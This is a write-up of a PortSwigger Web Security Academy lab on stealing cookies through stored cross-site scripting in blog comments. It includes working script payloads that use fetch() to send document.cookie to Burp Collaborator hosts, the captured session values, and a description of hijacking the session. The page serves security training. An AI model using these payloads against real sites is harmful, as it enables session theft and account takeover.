---
title: "Cookie Theft via XSS | PortSwigger"
description: >-
  Cookie Theft via XSS notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cookie Theft via XSS

### Exploiting Cross-site Scripting to Steal Cookies

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies" %}

The lab has a XSS vulnerability stored in the blog comment function. A victim user consults the comments after publication. The educational objective is to understand how a client-side injection can lead to the exfiltion of session information and how to protect it.

The comment field does not apply sufficient encoding or escape for user input, allowing the browser to inject content when another user displays the page.

```javascript
<script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (420).png" alt="" width="527"><figcaption></figcaption></figure>

We use `fetch` to make requests:

```javascript
<script>
  fetch("https://o0ppmd5fv2hmt8tb190bl5cy4pagy9my.oastify.com/" + "/jordan");
</script>
```

The request arrives on the listening infrastructure.

<figure><img src="../../.gitbook/assets/image (421).png" alt=""><figcaption></figcaption></figure>

We send the session cookie:

```javascript
<script>
  fetch("https://3gk42slubhx19n9qhogq1ksdk4qvep2e.oastify.com?cookie=" + document.cookie);
</script>
```

<figure><img src="../../.gitbook/assets/image (422).png" alt=""><figcaption></figcaption></figure>

```
secret=QplRMu1d8Cvif8Ai7En7j3ADRb0DZxa0;
session=sw0gW8IuyBITTD0ChgDydWcmuFx5J79D
```

We then replace the session cookie.

<figure><img src="../../.gitbook/assets/image (423).png" alt=""><figcaption></figcaption></figure>

You can also encode the content in base64 before sending:

```javascript
<script>
  fetch("https://3gk42slubhx19n9qhogq1ksdk4qvep2e.oastify.com?cookie=" + btoa(document.cookie));
</script>
```
